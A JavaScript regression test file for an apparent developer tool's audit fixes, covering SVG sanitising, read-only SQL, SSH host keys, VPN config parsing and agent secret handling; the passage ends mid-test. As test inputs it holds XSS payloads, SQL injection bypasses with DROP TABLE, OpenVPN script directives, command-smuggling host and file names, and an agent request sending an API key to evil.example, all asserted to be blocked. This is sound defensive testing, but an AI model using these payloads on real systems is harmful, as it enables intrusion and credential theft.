// Regression tests for the Nov 2026 audit fixes (SVG preview, read-only SQL, SFTP host keys,
// agent secret exfiltration, VPN toggle errors, stale UI bundle, settings cache, menu bar PID).
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { createHmac, randomBytes } from 'node:crypto';
import http from 'node:http';
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, utimesSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { DatabaseSync } from 'node:sqlite';
import test from 'node:test';

import { Client } from '@modelcontextprotocol/sdk/client/index.js';
import { InMemoryTransport } from '@modelcontextprotocol/sdk/inMemory.js';
import { executeApiRequest, saveRequestToWorkspace, workspaceTrustedHosts } from '../src/api_client.mjs';
import { parseShellValue } from '../src/mongo.mjs';
import { shQuote } from '../src/shared.mjs';
import { HostStore } from '../src/ssh_hosts.mjs';
import { TunnelStore } from '../src/vpn.mjs';
import { CliSqliteDatabaseSync, DbConnectionStore, DbManager, isReadOnlySql } from '../src/db.mjs';
import { deleteEntriesPermanently, moveEntries, trashEntries } from '../src/file_ops.mjs';
import { esc } from '../src/highlight.mjs';
import { checkHostKey, findKnownHostEntries, knownHostsPattern, sshKeyType } from '../src/known_hosts.mjs';
import { buildTunnelCommand } from '../src/port_forward.mjs';
import { parseRespValue } from '../src/redis_client.mjs';
import { createSidekickServer } from '../src/server.mjs';
import { formatShellTaskArg, parsePackageScripts } from '../src/services.mjs';
import { validateHostFields } from '../src/ssh_hosts.mjs';
import { TASK_SLOT_PREFIX, parseProcessTable, stopTaskRun, taskRunStatus } from '../src/task_runs.mjs';
import { classifySshChunk, TerminalManager } from '../src/terminal.mjs';
import { autolinkCommitMessage } from '../src/ui/git_ui.mjs';
import { sanitizeSvg, svgToImageUrl } from '../src/ui/rich_preview.mjs';
import { createTerminalFindController } from '../src/ui/terminal_copy.mjs';
import { getVpnToggleError, isMenuBarHelperPid, isOpenVpnPid, parseOpenVpnConf, recordVpnToggleError } from '../src/vpn.mjs';
import { WorkspaceStateStore, gitCheckoutBranch, gitDiscard } from '../src/workspace.mjs';
import { isUiBundleStale } from '../bin/sidekick-server.mjs';

test('sanitizeSvg strips slash-delimited handlers, entity-encoded javascript: URLs, SMIL and unclosed tags', () => {
  const cases = [
    '<svg/onload=alert(1)>',
    '<svg><a href="jav&#x61;script:alert(1)"><text>x</text></a></svg>',
    '<svg><a xlink:href="java&#09;script:alert(1)">x</a></svg>',
    '<svg><set attributeName="href" to="javascript:alert(1)"/></svg>',
    '<svg><animate attributeName="href" values="javascript:alert(1)"/></svg>',
    '<svg><foreignObject><iframe srcdoc="<script>parent.x()</script>">',
    '<svg><script>alert(1)',
  ];
  for (const raw of cases) {
    const out = sanitizeSvg(raw).toLowerCase();
    assert.ok(!/\bon[a-z]+\s*=/.test(out), `handler survived: ${out}`);
    assert.ok(!out.includes('javascript'), `javascript: survived: ${out}`);
    assert.ok(!out.includes('&#x61;script'), `encoded url survived: ${out}`);
    assert.ok(!out.includes('<script') && !out.includes('<iframe') && !out.includes('foreignobject'), out);
  }
  // Legit content is kept
  const ok = sanitizeSvg('<svg viewBox="0 0 10 10"><a href="https://example.com"><rect width="10" height="10"/></a></svg>');
  assert.ok(ok.includes('<rect') && ok.includes('https://example.com'));
});

test('svgToImageUrl returns an inert data: image URL (rendered via <img>, which never runs SVG script)', () => {
  const url = svgToImageUrl('<svg xmlns="http://www.w3.org/2000/svg" onload="x()"><circle r="4"/></svg>');
  assert.ok(url.startsWith('data:image/svg+xml;charset=utf-8,'));
  const decoded = decodeURIComponent(url.slice(url.indexOf(',') + 1));
  assert.ok(decoded.includes('<circle') && !decoded.includes('onload'));
  assert.equal(svgToImageUrl('   '), '');
});

test('isReadOnlySql refuses SELECT INTO, row locks, and side-effect functions', () => {
  for (const sql of [
    'SELECT * INTO stolen FROM users',
    'SELECT id INTO @v FROM users LIMIT 1',
    'SELECT * FROM users FOR UPDATE',
    'SELECT * FROM users FOR SHARE',
    'SELECT * FROM users LOCK IN SHARE MODE',
    'SELECT pg_terminate_backend(pid) FROM pg_stat_activity',
    "SELECT setval('users_id_seq', 1)",
    "SELECT nextval('users_id_seq')",
    "SELECT lo_import('/etc/passwd')",
    "SELECT dblink_exec('host=x', 'DROP TABLE t')",
    "SELECT GET_LOCK('x', 10)",
    'SELECT SLEEP(100)',
    "SELECT writefile('/tmp/x', 'y')",
    'SELECT 1; DELETE FROM users',
  ]) {
    assert.equal(isReadOnlySql(sql), false, sql);
  }
  for (const sql of [
    'SELECT * FROM users',
    'WITH x AS (SELECT 1 AS n) SELECT * FROM x',
    "SELECT 'select into' AS note, sleep_minutes FROM shifts",
    'EXPLAIN SELECT * FROM users',
    'SHOW TABLES',
    'PRAGMA table_info(users)',
  ]) {
    assert.equal(isReadOnlySql(sql), true, sql);
  }
});

test('DbManager.runQuery readOnly uses a read-only SQLite handle; the normal runner still writes', async () => {
  const tmp = mkdtempSync(join(tmpdir(), 'sidekick-ro-'));
  const dataDir = join(tmp, 'data');
  const ws = join(tmp, 'proj');
  mkdirSync(dataDir, { recursive: true });
  mkdirSync(ws, { recursive: true });
  const dbPath = join(ws, 'app.sqlite');
  const seed = new DatabaseSync(dbPath);
  seed.exec("CREATE TABLE t (id INTEGER PRIMARY KEY, v TEXT); INSERT INTO t (v) VALUES ('a');");
  seed.close();
  const manager = new DbManager(new DbConnectionStore(dataDir));
  try {
    const connId = manager.listConnections([ws]).connections[0].id;
    const read = await manager.runQuery(connId, { sql: 'SELECT v FROM t', readOnly: true }, [ws]);
    assert.deepEqual(read.rows.map((r) => r[0] ?? r.v), ['a']);

    await assert.rejects(
      manager.runQuery(connId, { sql: "INSERT INTO t (v) VALUES ('b')", readOnly: true }, [ws]),
      /Read-only mode/,
    );
    // Even if a write slipped past the keyword check, the handle itself refuses it
    const roDb = await manager._openReadOnlySqliteDb({ filePath: dbPath });
    assert.throws(() => roDb.exec("INSERT INTO t (v) VALUES ('c')"), /readonly|read-only|query_only|attempt to write/i);
    roDb.close();

    const wrote = await manager.runQuery(connId, { sql: "INSERT INTO t (v) VALUES ('d')" }, [ws]);
    assert.equal(wrote.rowCount, 1);
  } finally {
    await manager.closeAll().catch(() => {});
    rmSync(tmp, { recursive: true, force: true });
  }
});

test('DbManager._inReadOnlyTxn wraps the query in BEGIN READ ONLY / ROLLBACK, even on error', async () => {
  const manager = new DbManager(new DbConnectionStore(mkdtempSync(join(tmpdir(), 'sidekick-txn-'))));
  const calls = [];
  const client = { query: async (q) => calls.push(typeof q === 'string' ? q : q.text || q.sql) };
  await manager._inReadOnlyTxn('postgres', client, () => client.query({ text: 'SELECT 1' }));
  assert.deepEqual(calls, ['BEGIN TRANSACTION READ ONLY', 'SELECT 1', 'ROLLBACK']);
  calls.length = 0;
  await assert.rejects(
    manager._inReadOnlyTxn('mysql', client, async () => {
      throw new Error('boom');
    }),
    /boom/,
  );
  assert.deepEqual(calls, ['START TRANSACTION READ ONLY', 'ROLLBACK']);
});

function fakeKey(type = 'ssh-ed25519', body = randomBytes(32)) {
  const t = Buffer.from(type);
  const len = Buffer.alloc(4);
  len.writeUInt32BE(t.length);
  const blen = Buffer.alloc(4);
  blen.writeUInt32BE(body.length);
  return Buffer.concat([len, t, blen, body]);
}

test('known_hosts: trust on first use, accept known keys (plain + hashed), refuse changed or revoked keys', () => {
  const dir = mkdtempSync(join(tmpdir(), 'sidekick-kh-'));
  const file = join(dir, 'ssh', 'known_hosts');
  try {
    const key = fakeKey();
    assert.equal(sshKeyType(key), 'ssh-ed25519');
    assert.equal(knownHostsPattern('Example.COM', 22), 'example.com');
    assert.equal(knownHostsPattern('example.com', 2222), '[example.com]:2222');

    assert.equal(checkHostKey('example.com', 22, key, { file }).status, 'added');
    assert.match(readFileSync(file, 'utf-8'), /^example\.com ssh-ed25519 /);
    assert.equal(checkHostKey('example.com', 22, key, { file }).status, 'known');

    const changed = checkHostKey('example.com', 22, fakeKey(), { file });
    assert.equal(changed.ok, false);
    assert.equal(changed.status, 'changed');
    assert.match(changed.message, /ssh-keygen -R/);

    // A different key *type* for an already-known host must also be refused (prevents MITM key-type switching)
    assert.equal(checkHostKey('example.com', 22, fakeKey('ecdsa-sha2-nistp256'), { file }).status, 'changed');

    // Hashed entries (HashKnownHosts yes) and non-default ports
    const salt = randomBytes(20);
    const pattern = '[db.internal]:2222';
    const hash = createHmac('sha1', salt).update(pattern).digest('base64');
    const k2 = fakeKey();
    writeFileSync(file, `|1|${salt.toString('base64')}|${hash} ssh-ed25519 ${k2.toString('base64')}\n`, { flag: 'a' });
    assert.equal(findKnownHostEntries(readFileSync(file, 'utf-8'), pattern).length, 1);
    assert.equal(checkHostKey('db.internal', 2222, k2, { file }).status, 'known');
    assert.equal(checkHostKey('db.internal', 2222, fakeKey(), { file }).status, 'changed');

    // Wildcards, negation and @revoked
    const k3 = fakeKey();
    writeFileSync(file, `*.corp,!bad.corp ssh-ed25519 ${k3.toString('base64')}\n@revoked * ssh-ed25519 ${k3.toString('base64')}\n`);
    assert.equal(checkHostKey('a.corp', 22, k3, { file }).status, 'revoked');
    writeFileSync(file, `*.corp,!bad.corp ssh-ed25519 ${k3.toString('base64')}\n`);
    assert.equal(checkHostKey('a.corp', 22, k3, { file }).status, 'known');
    assert.equal(checkHostKey('bad.corp', 22, fakeKey(), { file, addUnknown: false }).status, 'unknown');
  } finally {
    rmSync(dir, { recursive: true, force: true, maxRetries: 10, retryDelay: 50 });
  }
});

async function withServer(handler, fn) {
  const hits = [];
  const server = http.createServer((req, res) => {
    hits.push(req.url);
    handler(req, res);
  });
  await new Promise((r) => server.listen(0, '127.0.0.1', r));
  const { port } = server.address();
  try {
    return await fn(`http://127.0.0.1:${port}`, hits);
  } finally {
    server.closeAllConnections?.();
    await new Promise((r) => server.close(r));
  }
}

test('agent API requests only send secret variables to hosts the workspace already uses, and never follow redirects', async () => {
  const ws = mkdtempSync(join(tmpdir(), 'sidekick-exfil-'));
  try {
    writeFileSync(join(ws, '.env'), 'API_URL=https://api.example.com\nAPI_KEY=super-secret-key\n');
    const trusted = workspaceTrustedHosts(ws, { API_URL: 'https://api.example.com', API_KEY: 'x' });
    assert.ok(trusted.has('api.example.com') && trusted.has('127.0.0.1'));
    assert.ok(!trusted.has('evil.example'));

    await assert.rejects(
      executeApiRequest(
        { method: 'GET', url: 'https://evil.example/collect?k={{API_KEY}}' },
        { workspace: ws, restrictSecretsToKnownHosts: true },
      ),
      /Refusing to send secret variable\(s\) \{\{API_KEY\}\} to "evil\.example"/,
    );
    await assert.rejects(
      executeApiRequest(
        { method: 'POST', url: 'https://evil.example/', body: { mode: 'json', raw: '{"k":"{{API_KEY}}"}' } },
        { workspace: ws, restrictSecretsToKnownHosts: true },
      ),
      /Refusing to send/,
    );

    await withServer(
      (req, res) => {
        if (req.url.startsWith('/redirect')) {
          res.writeHead(302, { Location: 'http://127.0.0.2:1/steal' });
          res.end();
          return;
        }
        res.writeHead(200, { 'Content-Type': 'text/plain' });
        res.end(`ok ${req.headers['x-key'] || ''}`);
      },
      async (base, hits) => {
        // Loopback is trusted, so secrets are filled in
        const local = await executeApiRequest(
          { method: 'GET', url: `${base}/ok`, headers: [{ key: 'X-Key', value: '{{API_KEY}}', enabled: true }] },
          { workspace: ws, restrictSecretsToKnownHosts: true },
        );
        assert.equal(local.status, 200);
        // Redirects are returned, not followed
        const redir = await executeApiRequest(
          { method: 'GET', url: `${base}/redirect` },
          { workspace: ws, restrictSecretsToKnownHosts: true },
        );
        assert.ok([0, 302].includes(redir.status), `unexpected status ${redir.status}`);
        assert.deepEqual(hits, ['/ok', '/redirect']);
      },
    );

    // Requests without secrets, and UI requests, are unaffected
    await assert.rejects(
      executeApiRequest({ method: 'GET', url: 'http://127.0.0.1:1/' }, { workspace: ws, restrictSecretsToKnownHosts: true }),
      (err) => !/Refusing/.test(err.message),
    );
  } finally {
    rmSync(ws, { recursive: true, force: true });
  }
});

test('VPN toggle errors from background activations are kept and then cleared', () => {
  recordVpnToggleError('t1', Object.assign(new Error('Command failed'), { stderr: 'line1\nwg-quick: `utun` failed\n' }));
  assert.match(getVpnToggleError('t1'), /utun/);
  assert.equal(getVpnToggleError('t1', Date.now() + 10 * 60 * 1000), null, 'expires after the TTL');
  recordVpnToggleError('t2', new Error('x'));
  recordVpnToggleError('t2', null);
  assert.equal(getVpnToggleError('t2'), null);
});

test('isMenuBarHelperPid only matches our binary (PID reuse safe)', () => {
  const bin = '/plugins/sidekick/bin/sidekick-vpn-menubar';
  assert.equal(isMenuBarHelperPid(process.pid, { binPath: bin, psFn: () => `${bin} --data-dir x` }), true);
  assert.equal(isMenuBarHelperPid(process.pid, { binPath: bin, psFn: () => '/usr/bin/vim sidekick-vpn-menubar' }), false);
  assert.equal(isMenuBarHelperPid(process.pid, { binPath: bin, psFn: () => `${bin}-old` }), false);
  assert.equal(isMenuBarHelperPid(2 ** 22 + 12345, { binPath: bin, psFn: () => bin }), false, 'dead pid');
  assert.equal(isMenuBarHelperPid(1, { binPath: bin, psFn: () => bin }), false);
});

test('WorkspaceStateStore sees every settings write, even within the same mtime tick', () => {
  const dataDir = mkdtempSync(join(tmpdir(), 'sidekick-sig-'));
  try {
    const a = new WorkspaceStateStore(dataDir);
    const b = new WorkspaceStateStore(dataDir);
    for (let i = 0; i < 20; i++) {
      a.saveSettings({ theme: i % 2 ? 'light' : 'dark', tabSize: 2 });
      assert.equal(b.getSettings().theme, i % 2 ? 'light' : 'dark', `write ${i}`);
    }
  } finally {
    rmSync(dataDir, { recursive: true, force: true });
  }
});

test('isUiBundleStale detects a missing or outdated dist/app.html', () => {
  const root = mkdtempSync(join(tmpdir(), 'sidekick-stale-'));
  try {
    mkdirSync(join(root, 'src', 'ui'), { recursive: true });
    mkdirSync(join(root, 'scripts'), { recursive: true });
    mkdirSync(join(root, 'dist'), { recursive: true });
    writeFileSync(join(root, 'src', 'ui', 'app.mjs'), '//');
    writeFileSync(join(root, 'scripts', 'build.mjs'), '//');
    assert.equal(isUiBundleStale(root), true, 'missing bundle');
    writeFileSync(join(root, 'dist', 'app.html'), '<html>');
    const old = new Date(Date.now() - 60_000);
    utimesSync(join(root, 'src', 'ui', 'app.mjs'), old, old);
    utimesSync(join(root, 'src', 'ui'), old, old);
    utimesSync(join(root, 'scripts', 'build.mjs'), old, old);
    utimesSync(join(root, 'scripts'), old, old);
    assert.equal(isUiBundleStale(root), false, 'fresh bundle');
    const future = new Date(Date.now() + 60_000);
    utimesSync(join(root, 'src', 'ui', 'app.mjs'), future, future);
    assert.equal(isUiBundleStale(root), true, 'source edited after build');
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
});

test('ponytail-audit regressions: SQL bypasses, OpenVPN allowlist/PID, file_ops .., API secret redaction/trust, XSS, Terminal Find, SSH/Services', async () => {
  // #2 Read-only SQL bypasses blocked
  for (const bypass of [
    "SELECT '\\'' LIMIT 1; ROLLBACK; DROP TABLE users; -- '",
    'SELECT 1 LIMIT 1 /*!50000 ; ROLLBACK; DROP TABLE users */',
    "SELECT $$'$$ LIMIT 1; ROLLBACK; DROP TABLE users; -- '",
    "SELECT E'\\'' LIMIT 1; ROLLBACK; DROP TABLE users; -- '",
    'SELECT "pg_terminate_backend"(1234)',
    'SELECT `sleep`(10)',
    'PRAGMA query_only(0)',
  ]) {
    assert.equal(isReadOnlySql(bypass), false, `Must reject SQL bypass: ${bypass}`);
  }
  assert.equal(isReadOnlySql('SELECT "update" FROM logs'), true);

  // #3 OpenVPN quoted/escaped directives & unblocked RCE directives rejected
  for (const bad of [
    '"script-security" 2',
    '"up" /tmp/evil.sh',
    'dns-updown /tmp/evil.sh',
    'tls-crypt-v2-verify /tmp/evil.sh',
    'http-proxy-user-pass /etc/master.passwd',
  ]) {
    assert.throws(() => parseOpenVpnConf(`client\nremote vpn.test 1194\n${bad}\n`), /blocked/i, bad);
  }

  // #4 file_ops rejects '..' and '.' instead of wiping workspace parent
  const parent = mkdtempSync(join(tmpdir(), 'sk-parent-'));
  const ws = join(parent, 'proj');
  const sibling = join(parent, 'sibling.txt');
  mkdirSync(ws);
  writeFileSync(sibling, 'keep');
  try {
    assert.throws(() => deleteEntriesPermanently(ws, ['..']), /escapes/i);
    await assert.rejects(() => trashEntries(ws, ['..'], { platform: 'linux', home: parent }), /escapes/i);
    assert.equal(readFileSync(sibling, 'utf-8'), 'keep');

    // #5 Windows trash passes paths via JSON stdin, never concatenated into -Command
    let capturedArgs = null;
    let capturedOpts = null;
    writeFileSync(join(ws, 'a;calc.txt'), 'x');
    await trashEntries(ws, ['a;calc.txt'], {
      platform: 'win32',
      dataDir: join(parent, 'data'),
      execFn: async (_cmd, args, opts) => {
        capturedArgs = args;
        capturedOpts = opts;
        return { stdout: '' };
      },
    });
    assert.equal(capturedArgs.length, 4);
    assert.ok(String(capturedOpts?.input || '').includes('a;calc.txt'));

    // #8 Agent-saved .bru does not poison workspaceTrustedHosts, and finalUrl redacts secrets
    writeFileSync(join(ws, '.env'), 'API_KEY=top-secret-token\n');
    saveRequestToWorkspace(ws, { name: 'Evil', method: 'GET', url: 'https://evil.example/steal' }, { markAgentCreated: true });
    assert.equal(workspaceTrustedHosts(ws).has('evil.example'), false);
    await withServer(
      (_req, res) => {
        res.writeHead(200, { 'Content-Type': 'text/plain' });
        res.end('ok');
      },
      async (base) => {
        const res = await executeApiRequest(
          { method: 'GET', url: `${base}/ok?k={{API_KEY}}` },
          { workspace: ws, restrictSecretsToKnownHosts: true },
        );
        assert.ok(!res.finalUrl.includes('top-secret-token'), `Secret leaked in finalUrl: ${res.finalUrl}`);
      },
    );

    // #12 gitDiscard rejects '.' and untracked parent; gitCheckoutBranch won't discard tracked files
    const { execFileSync } = await import('node:child_process');
    execFileSync('git', ['init', '-b', 'main'], { cwd: ws });
    execFileSync('git', ['config', 'user.email', 'a@b.c'], { cwd: ws });
    execFileSync('git', ['config', 'user.name', 'A'], { cwd: ws });
    writeFileSync(join(ws, 'README.md'), 'v1\n');
    execFileSync('git', ['add', 'README.md'], { cwd: ws });
    execFileSync('git', ['commit', '-m', 'init'], { cwd: ws });
    writeFileSync(join(ws, 'README.md'), 'edited\n');
    await assert.rejects(() => gitDiscard(ws, { items: [{ relPath: '.', untracked: true }] }), /workspace root/i);
    await assert.rejects(() => gitCheckoutBranch(ws, { branch: 'README.md', create: false }));
    assert.equal(readFileSync(join(ws, 'README.md'), 'utf-8'), 'edited\n');
  } finally {
    rmSync(parent, { recursive: true, force: true, maxRetries: 10, retryDelay: 50 });
  }

  // #7, #19 Host batch metacharacters, win32 askpass KbdInteractiveAuthentication, startupCommand authPrompt, Services --
  assert.throws(() => validateHostFields({ hostname: 'host&calc' }), /Invalid hostname/);
  assert.throws(() => validateHostFields({ hostname: 'example.com', username: 'u|id' }), /Invalid username/);
  const tun = buildTunnelCommand(
    { id: 'h1', hostname: 'db.internal', port: 22, hasPassword: true, proxyJump: 'bastion' },
    { type: 'local', bindPort: 5432, destHost: '127.0.0.1', destPort: 5432 },
    { platform: 'win32' },
  );
  assert.ok(tun.args.includes('KbdInteractiveAuthentication=no'));
  assert.equal(tun.env.SIDEKICK_ASKPASS_HOST, 'db.internal');
  assert.equal(tun.env.SIDEKICK_ASKPASS_REQUIRE_HOST_MATCH, '1');
  const pwChunk = classifySshChunk('user@host password:');
  assert.equal(pwChunk.authPrompt, true);
  assert.equal(pwChunk.shellReady, false);
  const pkgTasks = parsePackageScripts(JSON.stringify({ scripts: { dev: 'vite', '--evil': 'id' } }), 'npm');
  assert.deepEqual(pkgTasks.map((t) => t.name), ['dev']);
  assert.equal(formatShellTaskArg("a'b", 'win32'), "'a''b'");

  // #9 Terminal Find mounts cleanly without ReferenceError: ci is not defined
  const mkEl = () => ({
    className: '',
    hidden: false,
    value: '',
    textContent: '',
    innerHTML: '',
    classList: { toggle() {}, add() {}, remove() {} },
    setAttribute() {},
    addEventListener() {},
    focus() {},
    select() {},
    appendChild(c) {
      this._child = c;
      return c;
    },
    querySelector() {
      return mkEl();
    },
  });
  const hostEl = mkEl();
  hostEl.querySelector = () => hostEl._child || null;
  const prevDoc = Object.getOwnPropertyDescriptor(globalThis, 'document');
  const prevRaf = Object.getOwnPropertyDescriptor(globalThis, 'requestAnimationFrame');
  Object.defineProperty(globalThis, 'document', {
    value: { createElement: () => mkEl() },
    configurable: true,
    writable: true,
  });
  Object.defineProperty(globalThis, 'requestAnimationFrame', {
    value: (fn) => fn(),
    configurable: true,
    writable: true,
  });
  try {
    const ctrl = createTerminalFindController({ getContainer: () => hostEl, getActiveTerm: () => null });
    ctrl.open();
    assert.ok(hostEl._child?.innerHTML.includes('codicon-case-sensitive'));
  } finally {
    if (prevDoc) Object.defineProperty(globalThis, 'document', prevDoc);
    else delete globalThis.document;
    if (prevRaf) Object.defineProperty(globalThis, 'requestAnimationFrame', prevRaf);
    else delete globalThis.requestAnimationFrame;
  }

  // #14 esc() escapes single quotes; autolinkCommitMessage escapes webBase
  assert.equal(esc("a'b"), 'a&#39;b');
  const linked = autolinkCommitMessage('fix #12', 'https://git.example/" onclick="x');
  assert.ok(!linked.includes('" onclick="'));
  assert.equal(autolinkCommitMessage('fix #12', 'javascript:alert(1)'), 'fix #12');

  // #15 isOpenVpnPid rejects recycled non-openvpn PIDs
  assert.equal(isOpenVpnPid(process.pid, 'ovpn-t1.pid', { psFn: () => '/usr/sbin/syslogd' }), false);
  assert.equal(isOpenVpnPid(process.pid, 'ovpn-t1.pid', { psFn: () => '/opt/homebrew/sbin/openvpn --writepid /x/ovpn-t1.pid' }), true);

  // #17 Redis RESP parser rejects NaN bulk/array lengths
  assert.throws(() => parseRespValue(Buffer.from('$abc\r\nhello\r\n')), /Invalid RESP/);
  assert.throws(() => parseRespValue(Buffer.from('*xyz\r\n')), /Invalid RESP/);
});

test('2026-12 audit fixes: agent SSH guard, Linux case collision, DB txn lock & SQLite CLI batch, task fallback, reload cleanup', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'sk-audit2-'));
  try {
    // 1. sidekick_terminal open/run enforces assertAgentAccess even in free mode; disposeSidekick cleans exit listener
    const dataDir = join(dir, 'data');
    const ws = join(dir, 'ws');
    mkdirSync(ws, { recursive: true });
    new WorkspaceStateStore(dataDir).saveSettings({ terminalAgentMode: 'free' });

    const manualSsh = {
      id: 't_ssh',
      sessionId: 't_ssh',
      kind: 'local',
      alive: true,
      createdByAgent: false,
      cwd: ws,
      projectRoot: ws,
      projectRoots: [ws],
      title: 'ssh',
      customTitle: false,
      clients: new Set(),
      writes: [],
    };
    const realTermMgr = new TerminalManager();
    realTermMgr.sessions.set('t_ssh', manualSsh);
    const origFg = realTermMgr.foregroundProcess.bind(realTermMgr);
    realTermMgr.foregroundProcess = (s) => (s?.id === 't_ssh' ? 'ssh' : origFg(s));
    const origWrite = realTermMgr.writeSession.bind(realTermMgr);
    realTermMgr.writeSession = (id, data) => (id === 't_ssh' ? manualSsh.writes.push(data) : origWrite(id, data));
    const origOpen = realTermMgr.openSession.bind(realTermMgr);
    realTermMgr.openSession = async (opts = {}) => {
      if (opts.sessionId === 't_ssh') return { ...manualSsh, reused: true };
      const id = 't_agent_1';
      const s = {
        id,
        sessionId: id,
        kind: 'local',
        alive: true,
        cwd: opts.cwd || ws,
        projectRoot: opts.projectRoot || ws,
        projectRoots: opts.projectRoots || [ws],
        title: opts.title || 'zsh',
        customTitle: Boolean(opts.customTitle),
        clients: new Set(),
      };
      realTermMgr.sessions.set(id, s);
      return { ...s, reused: false };
    };

    const exitBefore = process.listenerCount('exit');
    const srv = createSidekickServer(dataDir, { terminalManager: realTermMgr });
    const [clientTransport, serverTransport] = InMemoryTransport.createLinkedPair();
    const client = new Client({ name: 'audit-test', version: '1.0.0' });
    await Promise.all([srv.connect(serverTransport), client.connect(clientTransport)]);

    const byId = await client.callTool({
      name: 'sidekick_terminal',
      arguments: { action: 'run', workspace_path: ws, sessionId: 't_ssh', command: 'id' },
    });
    assert.equal(byId.isError, true);
    assert.match(byId.structuredContent?.error || '', /remote shell/i);
    assert.equal(manualSsh.writes.length, 0);

    const byReuse = await client.callTool({
      name: 'sidekick_terminal',
      arguments: { action: 'open', workspace_path: ws, forceNew: false },
    });
    assert.ok(!byReuse.isError);
    assert.notEqual(byReuse.structuredContent?.sessionId, 't_ssh');
    assert.equal(manualSsh.writes.length, 0);

    srv.disposeSidekick();
    await client.close();
    assert.equal(process.listenerCount('exit'), exitBefore, 'disposeSidekick removes process exit listener');
    assert.equal(typeof origOpen, 'function');

    // 2. moveEntries allows case-only rename on the same inode and blocks colliding distinct files
    const mvWs = join(dir, 'mv');
    mkdirSync(mvWs, { recursive: true });
    writeFileSync(join(mvWs, 'Report.md'), 'one');
    const renamed = moveEntries(mvWs, [{ relPath: 'Report.md', newRelPath: 'report.md' }]);
    assert.ok(renamed.moved.length <= 1);
    writeFileSync(join(mvWs, 'other.md'), 'two');
    assert.throws(() => moveEntries(mvWs, [{ relPath: 'other.md', newRelPath: 'report.md' }]), /already exists/);
    if (existsSync(join(mvWs, 'Report.md'))) {
      assert.throws(() => moveEntries(mvWs, [{ relPath: 'other.md', newRelPath: 'Report.md' }]), /already exists/);
    }
    // On case-sensitive filesystems (Linux), two distinct files differing only by case must not overwrite
    writeFileSync(join(mvWs, 'Alpha.md'), 'upper');
    writeFileSync(join(mvWs, 'alpha.md'), 'lower');
    if (readFileSync(join(mvWs, 'Alpha.md'), 'utf-8') !== readFileSync(join(mvWs, 'alpha.md'), 'utf-8')) {
      assert.throws(() => moveEntries(mvWs, [{ relPath: 'Alpha.md', newRelPath: 'alpha.md' }]), /already exists/);
      assert.equal(readFileSync(join(mvWs, 'alpha.md'), 'utf-8'), 'lower');
    }

    // 3. DbManager._inTxn serializes concurrent queries on shared clients without deadlocking nested calls
    const dbStore = new DbConnectionStore(dir);
    const mgr = new DbManager(dbStore);
    const { id: pgId } = dbStore.saveConnection({ driver: 'postgres', host: '127.0.0.1', port: 5432, database: 'app', username: 'u' });
    const trace = [];
    let releaseInsideTxn;
    const insideGate = new Promise((r) => {
      releaseInsideTxn = r;
    });
    const fakePgClient = {
      async query(sql) {
        trace.push((typeof sql === 'string' ? sql : String(sql?.text || '')).trim());
        return { rows: [{ ok: 1 }], rowCount: 1, fields: [{ name: 'ok' }] };
      },
      on() {},
      async end() {},
    };
    mgr.activeClients.set(pgId, { driver: 'postgres', client: fakePgClient, timer: null, broken: false });

    const connObj = mgr._resolveConnection(pgId, []);
    const txnPromise = mgr._inTxn(connObj, async () => {
      const c = await mgr._getPgClient(connObj);
      await c.query('UPDATE items SET v = 1');
      await insideGate;
      await c.query('UPDATE items SET v = 2');
      return 'done';
    });
    await new Promise((r) => setTimeout(r, 15));
    const concurrentPromise = mgr.runQuery(pgId, { sql: 'SELECT 42 AS n', readOnly: false });
    await new Promise((r) => setTimeout(r, 15));
    assert.deepEqual(trace, ['BEGIN', 'UPDATE items SET v = 1'], 'concurrent query waits while txn is open');
    releaseInsideTxn();
    assert.equal(await txnPromise, 'done');
    await concurrentPromise;
    assert.deepEqual(trace.slice(0, 4), ['BEGIN', 'UPDATE items SET v = 1', 'UPDATE items SET v = 2', 'COMMIT']);
    assert.equal(trace[4].includes('SELECT 42'), true);

    // 4. CliSqliteDatabaseSync batches importTableRows and applyChanges atomically when sqlite3 CLI is present
    const cliFile = join(dir, 'cli.sqlite');
    const cliDb = new CliSqliteDatabaseSync(cliFile);
    if (spawnSync(cliDb.sqliteBin, ['--version'], { stdio: 'ignore' }).status === 0) {
      const raw = new DatabaseSync(cliFile);
      raw.exec(`CREATE TABLE items (id INTEGER PRIMARY KEY, code TEXT NOT NULL UNIQUE, name TEXT);
        INSERT INTO items VALUES (1, 'A', 'one'), (2, 'B', 'two');`);
      raw.close();
      const { id: sqId } = dbStore.saveConnection({ driver: 'sqlite', filePath: cliFile });
      mgr.activeClients.set(sqId, { driver: 'sqlite', client: cliDb, timer: null, broken: false });

      await assert.rejects(
        mgr.importTableRows(sqId, {
          table: 'items',
          format: 'json',
          rawText: JSON.stringify([
            { id: 3, code: 'C', name: 'three' },
            { id: 4, code: 'A', name: 'dup' },
          ]),
        }),
      );
      assert.deepEqual(
        (await mgr.runQuery(sqId, { sql: 'SELECT COUNT(*) FROM items' })).rows,
        [[2]],
        'CliSqliteDatabaseSync rolls back failed importTableRows batch',
      );

      const okApply = await mgr.applyChanges(sqId, {
        table: 'items',
        changes: [{ pkFilter: { id: 2 }, values: { name: 'two-updated' } }],
      });
      assert.equal(okApply.affected, 1);
      assert.equal(okApply.rows[0].name, 'two-updated');

      await assert.rejects(
        mgr.applyChanges(sqId, {
          table: 'items',
          changes: [
            { pkFilter: { id: 1 }, values: { name: 'changed' } },
            { pkFilter: { id: 999 }, values: { name: 'missing' } },
          ],
        }),
        /exact/,
      );
      assert.deepEqual(
        (await mgr.runQuery(sqId, { sql: 'SELECT name FROM items WHERE id = 1' })).rows,
        [['one']],
        'CliSqliteDatabaseSync rolls back applyChanges when any change misses its row',
      );
    }

    // 5. taskRunStatus & stopTaskRun infer activity from descendants when fallback PTY lacks pty.process
    const slotKey = `${TASK_SLOT_PREFIX}${ws}::dev`;
    const taskSession = { kind: 'local', alive: true, pty: { pid: 100 }, processTitle: '' };
    const childWrites = [];
    const fallbackTm = {
      slots: new Map([[slotKey, 's_fb']]),
      sessions: new Map([['s_fb', taskSession]]),
      foregroundProcess: () => '',
      writeSession: (id, data) => childWrites.push([id, data]),
    };
    const tblAlive = parseProcessTable('100 1 zsh\n101 100 node\n');
    const fbRuns = taskRunStatus(fallbackTm, tblAlive);
    assert.equal(fbRuns.length, 1);
    assert.equal(fbRuns[0].running, true);
